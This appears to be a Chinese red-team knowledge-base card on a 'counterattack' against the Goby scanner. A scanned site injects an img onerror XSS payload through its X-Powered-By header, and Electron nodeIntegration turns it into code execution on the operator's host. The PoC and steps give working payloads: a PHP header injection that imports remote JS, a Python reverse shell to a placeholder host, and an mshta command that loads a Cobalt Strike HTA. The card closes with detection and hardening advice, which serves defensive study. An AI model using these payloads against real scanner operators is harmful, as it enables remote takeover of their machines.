---
id: web-generic-xss-goby-xpoweredby-header-xss-import-node-rce
title: Goby 扫描器客户端 X-Powered-By 响应头 XSS：import 远程 JS 借 Electron nodeIntegration require child_process 反杀扫描主机
type: scenario
domain: web
path: web/generic/xss
technique: goby-xpoweredby-header-xss-import-node-integration-rce
aliases:
- Goby 反杀
- Goby X-Powered-By XSS
- 扫描器客户端 XSS RCE
- Electron 客户端 XSS import 远程 JS
- 扫描器操作员主机被控
tags:
- xss
- electron
- nodeintegration
- scanner
- goby
- counterattack
- rce
- red-team
- client-side
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V859
  verified_at: '2026-11-16T12:43:33+08:00'
  notes: 已对照原文10080全文与12图核对：X-Powered-By 头注入 <img onerror> 在 Goby 资产组件（PHP 标签）触发弹窗，import(unescape(http%3A//.../calc.js)) 远程 JS 用 require('child_process').exec 执行 calc、python 反弹 shell（nc 收 shell 截图）、mshta 加载 CS HTA（rundll32/powershell 上线截图）均与原文一致；同名 js 缓存需改名亦一致。修正一处失效 wiki 链接：web-generic-xss-desktop-client-xss-showsavefilepicker-bat-rce 不存在，改为实际 id desktop-client-xss-showsavefilepicker-bat-rce。未验证点：原文未标 Goby 版本/受影响区间（卡未设 affected_versions），nodeIntegration 开启为 PoC 效果推断。
---

## 一句话结论

Goby 扫描器把被扫描目标的 `X-Powered-By` 响应头原样当作 HTML 渲染在资产组件的 PHP 标签里；被扫站点把该响应头设为 `<img src=1 onerror=...>`，操作员在 Goby 中点击该资产时即在客户端页面执行脚本。由于 Goby 客户端是开启 Node 能力的 Electron 应用，`onerror` 中 `import(unescape('http://攻击者/x.js'))` 加载的远程 JS 可直接 `require('child_process').exec(...)` 在扫描器所在主机执行任意命令，进而反弹 shell 或 mshta 加载 Cobalt Strike HTA 上线，实现被扫方「反杀」扫描方。

## 原理

- **注入点**：Goby 在识别组件/指纹时直接展示被扫目标的响应头（如 `X-Powered-By`），未做 HTML 实体编码，将其值插入资产页面的组件标签内（截图显示 payload 就显示在 PHP 组件条上）。攻击者完全控制自己站点的响应头（`header("X-Powered-By: PHP/<img src=1 onerror=...>")`），所以「扫描」这个动作本身就是注入；操作员点击扫描结果/资产详情时页面上下文执行 payload。
- **XSS 验证**：`onerror=alert("xxxxx")` 成功弹窗，证明响应头值被当作 HTML 执行。
- **升级 RCE**：Goby 客户端基于 Electron/Chromium 且渲染进程开启 nodeIntegration（页面上下文可访问 Node 的 `require`）。payload 不在 `onerror` 内直接写大段代码，而是 `import(unescape('http%3A//x.x.x.x/calc.js'))` 动态 import 远程模块，模块内容 `(function(){require('child_process').exec('calc');})()`；加载执行后 Goby 主机弹出计算器。远程 JS 方式便于更换载荷、规避转义和长度限制。
- **落点利用**：把 js 内容替换为 Python 反弹 shell 命令即可让 Goby 主机反连攻击者 nc 监听；或 `mshta http://x.x.x.x/evil.hta` 执行 Cobalt Strike 生成的 VBA/powershell HTA（文章测试 Windows 7/10 企业版可上线），也可用 CS 的 Host File 功能直接从 CS 服务器加载文件。
- **为何成立**：安全工具扫描不可信目标时，把目标返回的头部/元数据当作可信 UI 内容渲染，而客户端又保留 Node 权限，于是形成「被扫目标 → 扫描器操作员主机」的反向控制路径；这与「扫描器扫到我，我就打扫描器」的对抗思路一致。
- **缓存细节**：Goby 内嵌 Chrome 对同名 js 只请求一次并缓存，修改载荷时需同时改内容与文件名。

## 触发条件

- 攻击者控制被扫描站点，能设置任意 `X-Powered-By`（或其他被 Goby 原样渲染的响应字段）响应头。
- 目标 Goby 客户端版本存在响应头未转义渲染问题，且 Electron 渲染进程可用 `require`（nodeIntegration 开启/旧版默认）。
- 操作员在 Goby 中点击该资产的扫描结果/详情页，触发页面内 `onerror` 等事件。
- 扫描器主机可访问攻击者的 JS 地址（用于 import/l 加载载荷），且允许 `mshta`、Python 等执行。

## 利用步骤

1. 在被扫站点设置响应头：`X-Powered-By: PHP/<img src=1 onerror=import(unescape('http://攻击者/calc.js'))>`（index.php 里用 `header()` 设置）。
2. 在攻击者 Web 根目录放置 `calc.js`，内容为 `require('child_process').exec('calc')` 自执行函数。
3. Goby 扫描该站点，操作员查看资产详情，`onerror` 触发 XSS 并 import 远程 js，Goby 主机执行 `calc` 验证。
4. 换载荷：js 改为 Python 反弹 shell 命令，攻击者 `nc -lvp <port>` 收 shell；或改为 `mshta http://攻击者/evil.hta` 上线 Cobalt Strike。

## PoC

被扫站点的响应头注入：

```php
<?php
header("X-Powered-By: PHP/<img src=1 onerror=import(unescape('http%3A//x.x.x.x/calc.js'))>");
?>
```

远程 JS 载荷（文件放攻击者 www 根目录）：

```javascript
// calc.js —— 验证 RCE
(function(){
  require('child_process').exec('calc');
})()

// shell.js —— 反弹 shell（把 IP/端口换成攻击者监听）
(function(){
  require('child_process').exec('python -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("x.x.x.x",xxx));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);\'');
})()

// 1.js —— mshta 加载 CS HTA 上线
(function(){
  require('child_process').exec('mshta http://x.x.x.x/evil.hta');
})();
```

操作员侧现象：点击资产后先弹窗（alert 验证），import 后 Goby 所在主机弹出计算器；换 shell.js 后攻击者 nc 收到 Goby 主机的 shell；换 1.js 后 CS 上线（listener 显示进程 rundll32.exe / powershell.exe）。

## 变体与关联

- 通用原理卡：[[web-generic-xss-electron-nodeintegration-renderer-rce]]（Electron nodeIntegration + 渲染进程 XSS → require child_process）；本卡是其「扫描器反杀」场景化：注入来自被扫站点响应头，载荷经 `import` 远程加载，目标为 Goby 客户端。
- 同类桌面客户端 XSS 链：[[desktop-client-xss-showsavefilepicker-bat-rce]]、[[web-generic-xss-electron-ipc-curl-file-read-bot-cookie]]。
- 变体：远程 JS 也可用 `fetch` + `eval` 等方式加载；被渲染字段不限于 X-Powered-By，凡是扫描器原样当 HTML 展示的目标控制字段（Server 头、标题、证书字段等）都可尝试。
- 对抗思路：扫描器/资产测绘客户端应视为不可信输入消费方；红队使用此类工具扫描敌意资产时应放在隔离/一次性机器并限制出网。

## 检测与防御

- 防御（工具侧）：对目标返回的所有字段做 HTML 转义后再渲染；Electron 关闭 nodeIntegration、开启 contextIsolation/sandbox，用 contextBridge 暴露最小 API；加 CSP 禁止远程脚本/内联事件。
- 防御（操作员侧）：用隔离虚拟机/跳板机运行扫描器并限制其对互联网的出站访问；升级 Goby 至修复版本。
- 检测：Web 日志/流量中出现 `X-Powered-By` 值包含 `<img`、`onerror`、`import(`、`unescape(`；扫描主机发起对陌生域名的 js/hta 请求；扫描器主机进程出现 `mshta`、`python -c` 反弹、`rundll32` 等异常子进程。
- 排查：Goby 资产页面出现 HTML 标签而非纯文本的版本号/组件名，即存在该渲染缺陷。
